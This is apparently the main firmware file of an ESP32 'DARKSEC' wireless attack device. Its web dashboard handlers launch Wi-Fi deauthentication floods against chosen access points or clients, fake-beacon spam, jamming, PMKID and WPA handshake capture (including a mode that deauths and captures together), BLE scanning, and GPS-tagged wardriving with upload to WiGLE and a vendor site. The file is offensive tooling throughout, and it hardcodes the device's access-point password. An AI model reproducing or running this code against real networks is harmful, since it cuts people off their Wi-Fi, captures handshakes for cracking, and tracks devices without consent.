#include <WiFi.h>
#include <WebServer.h>
#include "boards.h"
#include "darksec_banner.h"
#include "attack_engine.h"
#include "capture.h"
#include "ble.h"
#include "gpsbridge.h"
#include "sync.h"
#include "net.h"
#include "webui.h"

// ---- WiFi AP for phone ----
const char *AP_SSID = "DARKSEC_C5";
const char *AP_PASS = "darkseclabs";

WebServer server(80);
AttackEngine atk;

// ---- Phone GPS (pushed from the browser) ----
double gpsLat = 0, gpsLon = 0;
bool   gpsFix = false;
String gpsTime = "1970-01-01 00:00:00";

// ---- Wardriving state ----
#define WD_MAX 300
static uint8_t wdSeen[WD_MAX][6];
int  wdSeenN = 0;
bool wardriving = false;
uint32_t wardriveUntil = 0, lastWdScan = 0;

bool wdKnown(const uint8_t *b) {
  for (int i = 0; i < wdSeenN; i++) if (memcmp(wdSeen[i], b, 6) == 0) return true;
  return false;
}

void setLed() {
  uint8_t r = 0, g = 0, b = 0;
  if (wardriving)                 { r = 0;  g = 35; b = 35; }   // cyan
  else switch (atk.mode) {
    case 1: case 5:                 r = 70; g = 0;  b = 0;  break; // red: deauth/jammer
    case 2:                         r = 45; g = 0;  b = 45; break; // magenta: beacon
    case 3: case 4: case 6:         r = 0;  g = 0;  b = 70; break; // blue: capture
    default:                        r = 0;  g = 22; b = 0;         // green: idle
  }
  board_setLed(r, g, b);
}

// ---- HTTP Handlers ----
void handleRoot() { server.send_P(200, "text/html", INDEX_HTML); }

void handleStatus() {
  String j = "{";
  j += "\"chip\":\"C5\",";
  j += "\"ch\":" + String(WiFi.channel()) + ",";
  j += "\"clients\":" + String(WiFi.softAPgetStationNum()) + ",";
  j += "\"atk\":\"";
  if (atk.mode == 0) j += "IDLE";
  else if (atk.mode == 1) j += "DEAUTH";
  else if (atk.mode == 2) j += "BEACON";
  else if (atk.mode == 3) j += "SNIFF";
  j += "\",";
  j += "\"tx\":" + String(atk.stats.framesSent) + ",";
  j += "\"clients_hit\":" + String(atk.stats.clientsDeauthed) + ",";
  j += "\"wardrive\":" + String(wardriving ? "true" : "false") + ",";
  j += "\"wd_aps\":" + String(wdSeenN) + ",";
  j += "\"gps\":" + String(gpsFix ? "true" : "false") + ",";
  j += "\"lat\":" + String(gpsLat, 5) + ",\"lon\":" + String(gpsLon, 5) + "}";
  server.send(200, "application/json", j);
}

void handleScan() {
  int band = server.hasArg("band") ? server.arg("band").toInt() : 2;
  unsigned long t0 = millis();
  int n = WiFi.scanNetworks(false, true);
  String j = "{\"aps\":[";
  bool first = true;
  for (int i = 0; i < n; i++) {
    int ch = WiFi.channel(i);
    bool is5 = ch > 14;
    if (band == 0 && is5) continue;
    if (band == 1 && !is5) continue;
    wifi_auth_mode_t enc = WiFi.encryptionType(i);
    String ss = WiFi.SSID(i);
    ss.replace("\\", "\\\\"); ss.replace("\"", "\\\"");
    if (!first) j += ","; first = false;
    j += "{\"ssid\":\"" + ss + "\",\"bssid\":\"" + WiFi.BSSIDstr(i) + "\",";
    j += "\"rssi\":" + String(WiFi.RSSI(i)) + ",\"ch\":" + String(ch) + ",";
    j += "\"band\":\"" + String(is5 ? "5" : "2.4") + "\",\"enc\":\"";
    j += String(enc == WIFI_AUTH_OPEN ? "OPEN" :
           enc == WIFI_AUTH_WPA_PSK ? "WPA" :
           enc == WIFI_AUTH_WPA2_PSK ? "WPA2" :
           enc == WIFI_AUTH_WPA_WPA2_PSK ? "WPA/2" :
           enc == WIFI_AUTH_WPA2_ENTERPRISE ? "WPA2-E" :
           enc == WIFI_AUTH_WPA3_PSK ? "WPA3" :
           enc == WIFI_AUTH_WPA2_WPA3_PSK ? "WPA2/3" : "?");
    j += "\",\"open\":" + String(enc == WIFI_AUTH_OPEN ? "true" : "false") + "}";
  }
  j += "],\"ms\":" + String(millis() - t0) + "}";
  WiFi.scanDelete();
  server.send(200, "application/json", j);
}

void handleDeauth() {
  if (!server.hasArg("bssid")) {
    server.send(400, "application/json", "{\"err\":\"missing bssid\"}"); return;
  }
  uint8_t bssid[6], clientMac[6] = {0};
  if (sscanf(server.arg("bssid").c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    server.send(400, "application/json", "{\"err\":\"bad bssid format\"}"); return;
  }
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 30;
  bool targeted = false;
  if (server.hasArg("client")) {
    if (sscanf(server.arg("client").c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &clientMac[0], &clientMac[1], &clientMac[2], &clientMac[3], &clientMac[4], &clientMac[5]) == 6) {
      targeted = true;
    }
  }
  atk.startDeauth(bssid, targeted ? clientMac : nullptr, ch, secs * 1000UL);
  server.send(200, "application/json",
    "{\"ok\":true,\"mode\":\"deauth\",\"target\":\"" + (targeted ? String(server.arg("client")) : "broadcast") + "\",\"secs\":" + String(secs) + "}");
}

void handleBeacon() {
  if (!server.hasArg("ssids")) {
    server.send(400, "application/json", "{\"err\":\"missing ssids\"}"); return;
  }
  String list = server.arg("ssids");
  const char *ssidArray[24];
  uint8_t count = 0;
  int start = 0;
  while (count < 24 && start < (int)list.length()) {
    int nl = list.indexOf('\n', start);
    if (nl < 0) nl = list.length();
    String s = list.substring(start, nl);
    s.trim();
    if (s.length()) {
      ssidArray[count] = (const char *)atk.beaconList[count];
      s.toCharArray((char *)atk.beaconList[count], 33);
      count++;
    }
    start = nl + 1;
  }
  if (!count) { server.send(400, "application/json", "{\"err\":\"no valid ssids\"}"); return; }
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 60;
  atk.startBeacon(ssidArray, count, ch, secs * 1000UL);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"beacon\",\"count\":" + String(count) + ",\"secs\":" + String(secs) + "}");
}

void handleSniff() {
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 60;
  capReset();
  capture_start(ch);
  pcap_start();
  atk.startSniff(ch, secs * 1000UL);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"sniff\",\"ch\":" + String(ch) + ",\"secs\":" + String(secs) + "}");
}

// Combined passive capture (probes + eapol + deauth-detect + flock) on the AP channel = stays live
void handleMonitor() {
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 300;
  capReset();
  capture_start(ch);
  pcap_start();
  atk.startSniff(ch, secs * 1000UL);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"monitor\",\"ch\":" + String(ch) + "}");
}

void handleCapture() { server.send(200, "application/json", captureJson()); }

void handlePMKID() {
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 120;
  capReset();
  capture_start(ch);
  pcap_start();
  atk.startPMKID(ch, secs * 1000UL);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"pmkid\",\"secs\":" + String(secs) + "}");
}

void handleJammer() {
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 60;
  atk.startJammer(secs * 1000UL);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"jammer\",\"secs\":" + String(secs) + "}");
}

void handleFlock() {
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 60;
  capReset();
  capture_start(ch);
  pcap_start();
  atk.startFlockSniff(ch, secs * 1000UL);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"flock\",\"secs\":" + String(secs) + "}");
}

void writeFindings() {
  if (!sdReady) return;
  sdlog_finding("# DARKSEC capture session, pkts=" + String(capPkts) + " deauth_frames=" + String(capDeauth));
  for (int i = 0; i < capEapolN; i++)
    sdlog_finding("HANDSHAKE," + macStr(capEapol[i].ap) + "," + macStr(capEapol[i].cl) + "," + (capEapol[i].kind == 2 ? "PMKID" : "EAPOL"));
  for (int i = 0; i < capProbeN; i++) {
    String ss = capProbe[i].ssid; ss.replace(",", " ");
    sdlog_finding("PROBE," + macStr(capProbe[i].mac) + "," + ss + "," + String(capProbe[i].hits));
  }
}

void handleStop() {
  if (capActive) { writeFindings(); pcap_stop(); capture_stop(6); }
  if (bleActive) ble_stop();
  wardriving = false;
  atk.stop();
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"idle\"}");
}

void handleGPS() {
  if (server.hasArg("lat") && server.hasArg("lon")) {
    gpsLat = server.arg("lat").toDouble();
    gpsLon = server.arg("lon").toDouble();
    if (server.hasArg("t")) gpsTime = server.arg("t");
    gpsFix = true;
  }
  server.send(200, "application/json", "{\"ok\":true}");
}

const char *authTag(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN: return "[OPEN]";
    case WIFI_AUTH_WEP: return "[WEP]";
    case WIFI_AUTH_WPA_PSK: return "[WPA-PSK]";
    case WIFI_AUTH_WPA2_PSK: return "[WPA2-PSK-CCMP]";
    case WIFI_AUTH_WPA_WPA2_PSK: return "[WPA-WPA2-PSK]";
    case WIFI_AUTH_WPA3_PSK: return "[WPA3-SAE]";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "[WPA2-WPA3]";
    default: return "[WPA2]";
  }
}

void handleWardrive() {
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 600;
  wardrive_header();
  wdSeenN = 0;
  wardriving = true;
  wardriveUntil = millis() + secs * 1000UL;
  lastWdScan = 0;
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"wardrive\",\"secs\":" + String(secs) + "}");
}

// Handshake auto-capture: deauth a target AND capture on the same channel at once
void handleAutoHS() {
  if (!server.hasArg("bssid")) { server.send(400, "application/json", "{\"err\":\"missing bssid\"}"); return; }
  uint8_t bssid[6];
  if (sscanf(server.arg("bssid").c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    server.send(400, "application/json", "{\"err\":\"bad bssid\"}"); return;
  }
  uint8_t ch = server.hasArg("ch") ? server.arg("ch").toInt() : 6;
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 30;
  capReset();
  capture_start(ch);
  pcap_start();
  atk.startDeauth(bssid, nullptr, ch, secs * 1000UL);  // deauth + capture together
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"autohs\",\"secs\":" + String(secs) + "}");
}

void handleBLE() {
  uint32_t secs = server.hasArg("secs") ? server.arg("secs").toInt() : 30;
  ble_start(secs);
  server.send(200, "application/json", "{\"ok\":true,\"mode\":\"ble\",\"secs\":" + String(secs) + "}");
}
void handleBLEList() { server.send(200, "application/json", bleJson()); }

void handleSD()    { server.send(200, "application/json", sdStatusJson()); }

void handleSDget() {
  if (!server.hasArg("f")) { server.send(400, "text/plain", "missing f"); return; }
  String path = "/DARKSEC/" + server.arg("f");
  File f = SD.open(path, FILE_READ);
  if (!f) { server.send(404, "text/plain", "not found"); return; }
  server.sendHeader("Content-Disposition", "attachment; filename=" + server.arg("f"));
  server.streamFile(f, "application/octet-stream");
  f.close();
}

void displayStatus() {
  uint16_t c = (atk.mode > 0) ? RGB565(255, 46, 78) : RGB565(57, 255, 20);
  gfx->fillRect(0, DISP_H - 22, DISP_W, 22, RGB565(4, 8, 6));
  gfx->drawFastHLine(0, DISP_H - 22, DISP_W, c);
  gfx->setTextColor(c);
  gfx->setTextSize(1);

  if (DISP_W >= 240) {
    // Large landscape panel: single status line across the bottom.
    gfx->setCursor(6, DISP_H - 15);
    if (wardriving) {
      gfx->printf("** WARDRIVE ** aps:%d gps:%s", wdSeenN, gpsFix ? "LOCK" : "--");
    } else if (atk.mode == 0) {
      gfx->printf("AP:%s  %s  cli:%d", AP_SSID, WiFi.softAPIP().toString().c_str(),
                 WiFi.softAPgetStationNum());
    } else {
      const char *modes[] = {"", "DEAUTH", "BEACON", "SNIFF", "PMKID", "JAMMER", "FLOCK"};
      gfx->printf("** %s ** tx:%lu ch:%d", modes[atk.mode], atk.stats.framesSent, atk.target.ch);
    }
  } else {
    // Small panel (T-Dongle 160x80): two compact lines.
    gfx->setCursor(6, DISP_H - 18);
    if (wardriving) {
      gfx->printf("WD aps:%d gps:%s", wdSeenN, gpsFix ? "LOCK" : "--");
      gfx->setCursor(6, DISP_H - 9);
      gpsFix ? gfx->printf("%.5f,%.5f", gpsLat, gpsLon) : gfx->print("open GPS bridge");
    } else if (atk.mode == 0) {
      gfx->printf("AP %s cli:%d", WiFi.softAPIP().toString().c_str(), WiFi.softAPgetStationNum());
      gfx->setCursor(6, DISP_H - 9);
      gfx->print(AP_SSID);
    } else {
      const char *modes[] = {"", "DEAUTH", "BEACON", "SNIFF", "PMKID", "JAMMER", "FLOCK"};
      gfx->printf("%s tx:%lu", modes[atk.mode], atk.stats.framesSent);
      gfx->setCursor(6, DISP_H - 9);
      gfx->printf("ch:%d", atk.target.ch);
    }
  }
}

void setup() {
  // Display
  gfx->begin(DISP_SPEED);
  gfx->fillScreen(RGB565(26, 26, 46));
  ledcAttach(LCD_BL, 5000, 8);
  ledcWrite(LCD_BL, LCD_BL_INVERT ? (255 - 204) : 204);
#ifdef HAS_BANNER
  gfx->draw16bitRGBBitmap(0, 0, (uint16_t *)darksec_banner, BANNER_W, BANNER_H);
#else
  gfx->setTextColor(RGB565(57, 255, 20));
  gfx->setTextSize(2);
  gfx->setCursor(6, DISP_H / 2 - 18);
  gfx->print("DARKSEC");
  gfx->setTextColor(RGB565(255, 46, 78));
  gfx->setTextSize(1);
  gfx->setCursor(6, DISP_H / 2 + 2);
  gfx->print("C5 DECK  dual-band");
#endif

  // SD card (shared SPI bus)
  sdlog_init(sharedSPI);

  // WiFi: AP for the phone dashboard. STA interface stays up (needed for scanning),
  // but we do NOT auto-connect to a hotspot — on the dual-band C5 that reconnect
  // storm destabilizes the SoftAP. GPS comes from the HTTPS bridge instead.
  WiFi.persistent(false);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(AP_SSID, AP_PASS, 6);
  delay(200);

  // Server
  server.on("/", handleRoot);
  server.on("/api/status", handleStatus);
  server.on("/api/scan", handleScan);
  server.on("/api/deauth", handleDeauth);
  server.on("/api/beacon", handleBeacon);
  server.on("/api/sniff", handleSniff);
  server.on("/api/monitor", handleMonitor);
  server.on("/api/capture", handleCapture);
  server.on("/api/pmkid", handlePMKID);
  server.on("/api/jammer", handleJammer);
  server.on("/api/flock", handleFlock);
  server.on("/api/gps", handleGPS);
  server.on("/api/wardrive", handleWardrive);
  server.on("/api/autohs", handleAutoHS);
  server.on("/api/ble", handleBLE);
  server.on("/api/ble/list", handleBLEList);
  server.on("/api/sd", handleSD);
  server.on("/api/sd/get", handleSDget);
  server.on("/api/stop", handleStop);

  // DarkWars cloud sync (phone dashboard bridges the internet)
  sync_load();
  net_load();
  server.on("/api/config", []() { server.send(200, "application/json", syncConfigJson()); });
  server.on("/api/sync", HTTP_GET, []() {
    if (server.hasArg("key")) sync_saveKey(server.arg("key"));
    server.send(200, "application/json", "{\"ok\":true}");
  });
  server.on("/api/wd/csv", HTTP_GET, []() {
    bool ble = server.hasArg("ble") && server.arg("ble") == "1";
    String csv = syncBuildCsv(ble);
    if (!csv.length()) { server.send(404, "text/plain", "no data yet — run a wardrive first"); return; }
    server.send(200, "text/csv", csv);
  });

  // Direct deck upload (STA joins a saved WiFi): darkseclabs.com + WiGLE
  server.on("/api/net", HTTP_GET, []() { server.send(200, "application/json", netConfigJson()); });
  server.on("/api/net/set", HTTP_GET, []() {
    net_save(server.arg("ssid"), server.arg("pass"), server.arg("wglname"), server.arg("wglkey"));
    server.send(200, "application/json", "{\"ok\":true}");
  });
  server.on("/api/net/connect", HTTP_GET, []() {
    bool ok = net_connect(15000);
    server.send(200, "application/json", String("{\"ok\":") + (ok ? "true" : "false") + "}");
  });
  server.on("/api/net/disconnect", HTTP_GET, []() {
    net_disconnect();
    server.send(200, "application/json", "{\"ok\":true}");
  });
  server.on("/api/upload/darkwars", HTTP_GET, []() { server.send(200, "application/json", net_upload_darkwars()); });
  server.on("/api/upload/wigle", HTTP_GET, []() { server.send(200, "application/json", net_upload_wigle()); });
  server.onNotFound(handleRoot);
  server.begin();

  gps_https_start();   // HTTPS GPS bridge on :8443 (secure context for phone geolocation)

  atk.homeChannel = 6;
  displayStatus();
  setLed();
}

unsigned long lastDisplay = 0;
void loop() {
  server.handleClient();
  atk.tick();

  // Flush captured frames to SD while a capture session runs
  sdlog_drain();
  ble_tick();

  // If a capture session ended (timer expired), finalize files + stop promiscuous
  if (capActive && atk.mode == 0) {
    writeFindings();
    pcap_stop();
    capture_stop(6);
  }

  // Wardriving: scan every 5s, log new APs (Wigle CSV) tagged with phone GPS
  if (wardriving) {
    if (millis() >= wardriveUntil) {
      wardriving = false;
    } else if (millis() - lastWdScan > 5000) {
      lastWdScan = millis();
      int n = WiFi.scanNetworks(false, true);
      for (int i = 0; i < n && wdSeenN < WD_MAX; i++) {
        uint8_t *b = WiFi.BSSID(i);
        if (!b || wdKnown(b)) continue;
        memcpy(wdSeen[wdSeenN++], b, 6);
        wardrive_row(WiFi.BSSIDstr(i), WiFi.SSID(i), authTag(WiFi.encryptionType(i)),
                     WiFi.channel(i), WiFi.RSSI(i), gpsLat, gpsLon, gpsTime);
      }
      WiFi.scanDelete();
    }
  }

  if (millis() - lastDisplay > 1000) {
    displayStatus();
    setLed();
    lastDisplay = millis();
  }
}
